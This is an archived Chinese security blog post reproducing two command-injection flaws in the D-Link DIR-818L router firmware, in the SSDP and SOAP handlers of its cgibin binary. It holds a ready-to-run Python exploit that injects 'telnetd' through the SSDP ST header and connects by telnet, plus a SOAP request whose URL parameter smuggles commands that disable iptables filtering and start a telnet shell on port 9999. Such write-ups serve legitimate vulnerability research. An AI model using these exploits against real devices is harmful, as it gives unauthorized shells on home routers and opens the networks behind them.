---
title: D-Link-DIR-818l漏洞复现
author: Berial
blog_name: Berial's Blog
blog_url: https://berial.cn/
source_url: https://berial.cn/posts/D-Link-DIR-818l%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.html
published_at: '2025-04-03'
archived_at: '2027-01-01'
category: 04-vuln-research
tags:
- Hexo Theme Redefine
- IOT
- CVE
- D-Link
summary: Berial's Blog Of Pwn.
license: 版权归原作者所有
content_hash: sha256:a28ed8b1118e5ff0495ff62b1a328f87a1d61e54818437161ed67ad5e1181c49
---

> **原文标题**：D-Link-DIR-818l漏洞复现
> **作者 / 博客**：Berial（[Berial's Blog](https://berial.cn/)）
> **原文链接**：<https://berial.cn/posts/D-Link-DIR-818l%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.html>
> **发布日期**：2025-04-03 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 固件下载

<https://www.dlinktw.com.tw/techsupport/ProductInfo.aspx?m=DIR-818LW>

# 仿真模拟

用`firmAE`梭了。

# 漏洞分析

- 文件：`cgibin`
- 漏洞1：`ssdpcgi_main`
- 漏洞2：`soapcgi_main`

# ssdpcgi_main

![image-20250407011343949](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250407011343949.png)

image-20250407011343949

![image-20250407011404900](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250407011404900.png)

image-20250407011404900

![image-20250407011352851](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250407011352851.png)

image-20250407011352851

我们只要控制好v2，也就是HTTP_ST就可以进行命令拼接

这里需要了解`UPnP`协议栈中的`SSDP`协议，相关资料网上有很多，这里就不赘述了；

SSDP 基于 HTTPU（HTTP over UDP）协议工作，使用 UDP 协议在端口 1900 上发送和接收消息

![image-20250407005941037](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250407005941037.png)

image-20250407005941037

构造payload

```iseeu
M-SEARCH * HTTP/1.1
HOST: ip:port
ST: urn:device:1;telnetd
MX: 2
MAN: "ssdp:discover"
```

exp：

```iseeu
import sys
import os
import socket
from time import sleep
def config_payload(ip, port):
    header = "M-SEARCH * HTTP/1.1\n"
    header += "HOST:"+str(ip)+":"+str(port)+"\n"
    header += "ST:urn:device:1;telnetd\n"
    header += "MX:1\n"
    header += 'MAN:"ssdp:discover"'+"\n\n"
    return header
def send_conexion(ip, port, payload):
    sock=socket.socket(socket.AF_INET,socket.SOCK_DGRAM,socket.IPPROTO_UDP)
    sock.setsockopt(socket.IPPROTO_IP,socket.IP_MULTICAST_TTL,2)
    sock.sendto(payload,(ip, port))
    sock.close()
if __name__== "__main__":
    ip = raw_input("Router IP: ")
    port = 1900

headers = config_payload(ip, port)
send_conexion(ip, port, headers)
sleep(5)
os.system('telnet ' + str(ip))
```

![image-20250407013543160](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250407013543160.png)

image-20250407013543160

执行下其他命令试试

```iseeu
touch Berial.txt
```

![image-20250407013727412](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250407013727412.png)

image-20250407013727412

也是可以成功执行的。

# soapcgi_main

![image-20250407162759249](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250407162759249.png)

image-20250407162759249

我们还是找到了system可以执行拼接的命令，接着往上找控制的是哪个参数

![image-20250407162946617](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250407162946617.png)

image-20250407162946617

其实就是控制我们soap.cgi?后面的东西，然后分析下流程看需要构造哪些东西，soap的资料网上不是很多；

```iseeu
POST /soap.cgi?service=berial;iptables -P INPUT ACCEPT;iptables -P FORWARD ACCEPT;iptables -P OUTPUT ACCEPT;iptables -t nat -P PREROUTING ACCEPT;iptables -t nat -P OUTPUT ACCEPT;iptables -t nat -P POSTROUTING ACCEPT;telnetd -p 9999;whatever-invalid-shell HTTP/1.1
Host: 192.168.100.1:49152
Accept-Encoding: identity
Content-Length: 16
SOAPAction: "berial#berial"
Content-Type: text/xml
```

![image-20250407174252239](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250407174252239.png)

image-20250407174252239

![image-20250407174319655](https://berial123.oss-cn-beijing.aliyuncs.com/undefinedimage-20250407174319655.png)

image-20250407174319655
